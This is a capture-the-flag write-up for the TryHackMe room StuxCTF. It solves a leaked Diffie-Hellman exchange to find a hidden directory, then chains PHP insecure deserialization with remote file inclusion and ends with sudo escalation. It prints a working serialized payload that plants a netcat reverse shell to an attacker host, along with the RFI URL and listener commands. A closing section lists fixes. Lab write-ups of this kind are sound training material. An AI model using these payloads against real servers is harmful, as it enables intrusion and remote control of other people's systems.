# StuxCTF — TryHackMe (Medium)

**Techniques:** Diffie-Hellman key exchange solved from leaked public
values, hidden directory derived from the shared secret, PHP object
injection (insecure deserialization) chained with remote file inclusion,
trivial sudo misconfiguration

## Overview

The site's HTML source leaks all the public parameters of a Diffie-Hellman
key exchange, including both private exponents, an oversight that lets the
shared secret be computed directly instead of needing to break DH itself.
That secret becomes the name of a hidden directory, which runs a PHP file
handler vulnerable to insecure deserialization. Chaining that with remote
file inclusion gets code execution, and a wide-open sudo rule makes
privilege escalation essentially a non-issue.

## Recon

```bash
nmap -sCV 10.112.142.162
```

```
22/tcp open  ssh   OpenSSH 7.2p2
80/tcp open  http  Apache 2.4.18 — "Default Page"
```

`robots.txt` disallows `/StuxCTF/`, but that path just 404s, a decoy.

```bash
gobuster dir -u http://10.112.142.162 -w /usr/share/wordlists/dirb/common.txt
```

Nothing beyond the default page and `robots.txt`. The real lead is in the
page's own HTML source.

## Solving the Diffie-Hellman Exchange

The index page's HTML comment leaks the full exchange, both private values
included:

```
p: <large prime>
g: 7
a: 330
b: 450
g^c: <large number>
```

Normally leaking `a` and `b` (the private exponents) defeats the entire
point of DH, since the shared secret can just be computed directly instead
of needing to solve the discrete log problem:

```python
p = <...>
g = 7
a = 330
b = 450
gc = <...>

gca = (gc**a) % p
gcab = (gca**b) % p

print(str(gcab)[:128])
```

The first 128 digits of the resulting shared secret is the hidden
directory name:

```
http://10.112.142.162/<secret>/?file=index.php
```

## Leaking Source via the `file` Parameter

Requesting `index.php` through the `file` parameter returns an encoded
blob instead of executing it:

![Encoded output from ?file=index.php](images/file-param-encoded-output.png)

Decoding it is two layers: hex, then base64, both reversed:

![Decoding hex then base64](images/decode-hex-base64.png)

This reveals the actual PHP source behind the `file` parameter, a class
that deserializes attacker-supplied data.

## Exploitation: PHP Object Injection + RFI

Understanding the leaked code shows it expects a serialized `file` object,
not a plain file path or URL. A quick PHP script builds a matching payload:

```php
<?php
class file
{
    public $file = 'shell.php';
    public $data = '<?php shell_exec("nc -e /bin/bash <attacker-ip> 4444"); ?>';
}

echo(serialize(new file));
```

```bash
php shell.php > shell.txt
```

```
O:4:"file":2:{s:4:"file";s:9:"shell.php";s:4:"data";s:59:"<?php shell_exec(\"nc -e /bin/bash <attacker-ip> 4444\"); ?>";}
```

Hosting this and feeding it through the same `file` parameter (combining
the deserialization bug with remote file inclusion):

```bash
python3 -m http.server 8000
```

```
http://10.112.142.162/<secret>/?file=http://<attacker-ip>:8000/shell.txt
```

This writes `shell.php` to the target with attacker-controlled contents.
Triggering it directly:

```bash
nc -lvnp 4444
```

```
http://10.112.142.162/<secret>/shell.php
```

```
Connection received on 10.112.142.162 60840
```

**Why this works:** the app deserializes a user-supplied object without
validating its class or properties, and separately allows a remote URL
in the `file` parameter. Together, that's enough to drop an arbitrary
file with attacker-controlled contents onto the server and then execute
it.

## User Flag

```bash
cat user.txt
```

```
[REDACTED]
```

## Privilege Escalation: Wide-Open Sudo

```bash
sudo -l
```

```
User www-data may run the following commands on ubuntu:
    (ALL) NOPASSWD: ALL
```

```bash
sudo -i
cat /root/root.txt
```

```
[REDACTED]
```

## Fix It

- Never leak private exponents (or any private key material) in HTML,
  comments, or client-visible source. A key exchange is only as secure as
  its secrets staying secret.
- Don't deserialize user-controlled input (`unserialize()` in PHP) without
  strict validation of allowed classes, this is a well-known RCE primitive.
- Don't allow remote URLs in file-inclusion parameters; restrict `file`-
  style parameters to a fixed whitelist of local paths.
- `NOPASSWD: ALL` for a web server account is a worst-case sudo rule,
  functionally no privilege boundary at all. Grant only the specific
  commands a service account actually needs.
